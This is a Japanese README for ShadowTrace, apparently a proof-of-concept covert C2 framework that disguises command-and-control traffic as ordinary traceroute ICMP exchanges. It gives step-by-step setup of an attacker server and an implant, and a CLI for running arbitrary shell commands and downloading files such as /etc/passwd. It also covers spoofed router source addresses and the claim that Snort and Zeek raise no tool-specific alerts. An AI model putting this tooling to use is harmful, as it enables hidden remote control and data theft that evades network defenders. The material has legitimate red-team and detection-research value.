# ShadowTrace — Traceroute 擬態 Covert-Channel C2

[English](README.md) | **日本語**

ShadowTrace は、普通の `traceroute` に見えるトラフィックの中に C2 通信を隠す PoC
フレームワークです。インプラントは実 traceroute と同じように TTL を歩き、サーバは
「宛先未到達」の probe に ICMP Time Exceeded で応答 — その payload にデータを隠します。
結果は Echo Request のシーケンス番号フィールドに載って返ります。IDS の目には
セッション全体が「完遂された 1 回の traceroute」にしか見えません。

- **サーバ → インプラント (下り)**: ICMP Time Exceeded の payload にデータを隠します
  (1 パケット最大 520 バイト)。Time Exceeded は原因となった probe を quote する義務が
  あり、ここでは quote ヘッダを probe の完全コピーにするため、deep inspection を
  構造的に通過します
- **インプラント → サーバ (上り)**: 各 Echo Request probe の `ICMP.seq` フィールドに
  2 バイトのデータを載せます。IP 層には何も載せない (`IP.id` はカーネル風カウンタのまま)
- **セッション状態なし**: 各 probe は「欲しい位置」を宣言するだけ。パケットを紛失しても
  同じ位置を再要求するだけで回復します。上り転送の最後は 16bit md5 チェックサム —
  改ざん・注入された結果は破棄され、実行されません
- **idle も無音ではない**: queue が空の周期は、完遂された正常な traceroute
  (実ルータが prefix に応答し「宛先」が Echo Reply で応える) になります

## クイックスタート

### 1. 前提

```bash
python3 3.8+        # 両端
pip install scapy
sudo                # root (raw socket) を両端で
```

### 2. REAL_HOPS を決める

`tracert <C2_IP>` (Windows) / `traceroute <C2_IP>` (Linux) を実行し、出力行数を数える
(実ルータ数 + 1)。両端で同じ値を使います (1..29, 起動時に検証)。

### 3. サーバを起動 (attacker 側)

```bash
sudo python3 server.py <SERVER_IP> <REAL_HOPS> [--debug] [--spoof-exclude o1,o2]
# 例: サーバまでの経路が実ルータ 2 台 + サーバ自身
sudo python3 server.py 192.168.1.100 3
```

> **ICMP echo 注意**: サーバは OS の echo 自動応答を自動で無効化します
> (`/proc/sys/net/ipv4/icmp_echo_ignore_all=1`、終了時に復元)。これがないとカーネルが
> 全 probe に二重応答し、traceroute 擬態が崩れます。起動バナーに
> `OS ICMP reply : disabled` と出ます。read-only `/proc/sys` の硬化環境では設定が
> silently 失敗しうるため、`cat /proc/sys/net/ipv4/icmp_echo_ignore_all` で 1 である
> ことを確認し、ホスト上の他の ping 応答サービスも止めてください。

サーバ CLI:

```
C2> whoami                    # 任意のシェルコマンド (chunk 0 = "EXEC" ヘッダ)
C2> dl /etc/passwd copy.txt   # ファイル ダウンロード (chunk 0 = "SAVE" ヘッダ, md5 検証込み)
C2> queue / sessions / stats  # 状態表示
C2> clear                     # queue 消去
C2> drop all                  # 残留 session を全廃棄 (テスト後の掃除に)
C2> drop 192.168.1.50         # 特定送信元の session を廃棄
C2> exit
```

非対話運用: CLI は stdin を読むため FIFO から給電できます:

```bash
mkfifo /tmp/c2in
sleep 100000000 > /tmp/c2in &                 # FIFO を開いたまま保持 (EOF 防止)
sudo python3 server.py 192.168.1.100 3 < /tmp/c2in
echo 'whoami' > /tmp/c2in                     # コマンド投入
```

### 4. クライアントを起動 (implant 側)

```bash
sudo python3 client.py <C2_IP> <REAL_HOPS> [POLL_INTERVAL_SEC] [--debug] [--spoof-exclude o1,o2]
# 例: 5 秒間隔で poll
sudo python3 client.py 192.168.1.100 3 5
```

クライアントは無限ループで動作。**Ctrl+C** で停止。既定のログは静寂 (結果行のみ)、
`--debug` で全量ログに戻ります。

### 5. 動作の目安

| 操作 | 期待する結果 | 目安時間 |
|---|---|---|
| idle (queue 空き) | 完全な traceroute を繰り返す。server は Echo Reply (plain ping) のみ応答 | ~7 秒 / 周期 |
| `whoami` / `id` | コマンド配達 → 実行 → 結果上り | ~12 秒 |
| `dl` 24KB | 49 パケット。client 側に保存され md5 検証 | ~33 秒 |
| `dl` 3MB | 1 セッションで 5,767 パケット | ~36 分 |

成功時、client は実行結果と `DL verified <md5>` を表示。server は
`Transfer complete (N words, tag 0x….OK)` を表示します ("word" = 2 バイトの上り単位、
下記 *wire の仕組み* 参照)。

### オプション

| オプション | 意味 |
|---|---|
| `REAL_HOPS` | 宛先込み hop 数, 1..29。**両端で一致必須** |
| `POLL_INTERVAL_SEC` | client の poll 周期 (既定 5 秒 = idle traceroute 周期でもある) |
| `--debug` | 全量冗長ログ (既定 = 静寂) |
| `--spoof-exclude` | 偽装 IP 循環がスキップすべき /24 第 4 オクテット (カンマ区切り・両端同値)。循環を実ホストから遠ざける |

## wire の仕組み

双方向で同じアドレス指定方式を使います。各 probe は `ICMP.id` に 14bit の
**位置 (position)** を持っており、インプラントが位置を要求すると、サーバがその
位置そのもので応答します。下りと上りは独立した位置カウンタを持ちます。

| 質問 | 答え |
|---|---|
| インプラントはどう仕事を要求する? | 1 周期に 1 probe の poll (内部名 *badge*: `ICMP.id = [REQ \| 0]`, `seq = 0x5354`)。queue が空なら server は plain ping の Echo Reply で応答 — idle と同じ |
| 下りデータはどこにある? | Time Exceeded の **quote payload** 内: 64..520 バイト (フル chunk の Time Exceeded は wire 上ちょうど 576 バイト = RFC 1812 上限)。quote ヘッダは probe のバイト単位ミラー |
| 上りデータはどこにある? | Echo Request probe の `ICMP.seq`: **1 probe あたり 2 バイト** (仕様書では "word")。最終 probe ("FIN") は上り全体の 16bit md5 チェックサムを持つ |
| それ以外の probe は? | 通常の traceroute probe と同形状のパディング (内部名 "PAD")。完遂した行は「宛先発見」と同じく Echo Reply で応答 |
| 送信元 IP は? | server は偽装ルータ アドレス (server の /24 内を循環採番) から応答し、逆 TTL 勾配 (`64 − hop`) を保つ |
| パケットを紛失したら? | インプラントが同じ位置を再要求 — server はステートレスに応答するので再同期は不要。3 連続紛失でクリーン abort、次の poll で転送を再採用 |
| 未知の probe は? | plain ping の Echo Reply のみで応答 — C2 意味論なし |

## トラブル対処

| 症状 | 原因 / 対処 |
|---|---|
| 起動時に `[CFG] ERROR` | `REAL_HOPS` 欠落 or 1..29 外、または両端の不一致 — 同じ値を使う |
| Echo Reply 二重応答 / 擬態崩れ | OS が ping に自動応答している。server は `icmp_echo_ignore_all=1` を自分で設定する (終了時復元) が、read-only `/proc/sys` では silently 失敗しうる: `cat /proc/sys/net/ipv4/icmp_echo_ignore_all` で 1 を確認し、他の ping 応答サービスも停止 |
| queue 項目が配達されない | 残留 client プロセスが poll probe を横取り。残った `client.py` を kill |
| session が転送途中で止まる | 前回の残留 session — server CLI で `drop all` 後に再実行 |
| ある hop で応答がない | 偽装 IP 循環が実ホスト/基盤アドレスに衝突 — **両端**を `--spoof-exclude` (対象オクテット列挙) で再起動 |
| パケットを 1 つ紛失 | 正常: client が同じ位置を再要求して自動回復 |
| 3 連続紛失 | クリーン abort。次の poll で再採用 (対応不要) |
| `FIN tag mismatch` | 上りの改ざん/注入 → 設計どおり結果破棄。コマンドを再実行 |
| 完全無応答 | server crash — log 確認と md5 (下表) 照合後に再起動。また、server を **stdin FIFO リダイレクト (`< /tmp/c2in`) 無しで**起動すると CLI は死んだ TTY を読み続け、外部書き込みが永久に固まる — クイックスタート手順 3 どおりに再起動 |

## 性能 (lab, N=10)

単位の注記: 下り **chunk** = Time Exceeded 1 パケットに最大 520 バイト。上り chunk =
Echo Request 1 パケットに 2 バイト (仕様書では "word" と呼ぶ)。

| 指標 | 値 |
|---|---|
| idle 周期 (実ルータ 2 台) | ~7 秒, 完全 traceroute |
| シェルコマンド (`id`) 往復 | 中央値 12.4 秒 (poll ~1.5 秒 / 下り ~0.1 秒 / 上り ~9.7 秒) |
| 下り: 24KB ファイル | e2e 中央値 32.5 秒 → **下り実効 ~11.2 kbit/s** |
| 下りスケーリング | ~10.2–11.2 kbit/s でサイズ不変 (1KB → 3MB) |
| 下り容量 | 1 セッション ≈ 8.3 MB (3MB 実証, md5 一致) |
| 上り: 結果 | **~43 bit/s** (Echo Request 1 パケットに 2 バイト), 1 セッション ≈ 32KB |

帯域は pacing を守った完全模倣の代償です — pacing を外すと ~100 kbit/s
(約 10 倍) まで出ますが traceroute のテンポが崩れます。

## 検知

**Snort 3.12.2 (ET + Talos, 56,728 ルール) と Zeek 8.0.10** で Windows
`ping`/`tracert` baseline とともに走査: **ツール固有シグネチャの発火は 0**。
全 ShadowTrace pcap のアラート集合は実 `tracert` と完全同一 (汎用 Echo Reply
ルールのみ)。576 バイトの quote Time Exceeded はルールセット内に該当がありません。
同一バッテリーでは ptunnel-ng にツール固有指紋 ("OpenSSH in ICMP payload") が出る一方、
ShadowTrace と ping 擬態チャネルは出ません。

## ファイル

| ファイル | 役割 | md5 |
|------|------|-----|
| `server.py` | C2 サーバ | `8a54e7cbf45365017e1f37969149b882` |
| `client.py` | インプラント | `b472175565babc0fa6bba3b1ce154d1a` |

## 著者
[Daiki Ito](https://x.com/olc_felis)  
[Ayato Shitomi](https://x.com/AyatoShitomi)  
Masahiko Takenaka

## 備考

- Python 3.10 / scapy 2.5+、Docker lab (4 ホスト・実ルータ 2 hop) で検証
- 教育目的および許可されたセキュリティ検査に限って使用すること。自分が所有する、または
  明示的な許可を得たネットワーク内でのみ実行すること。
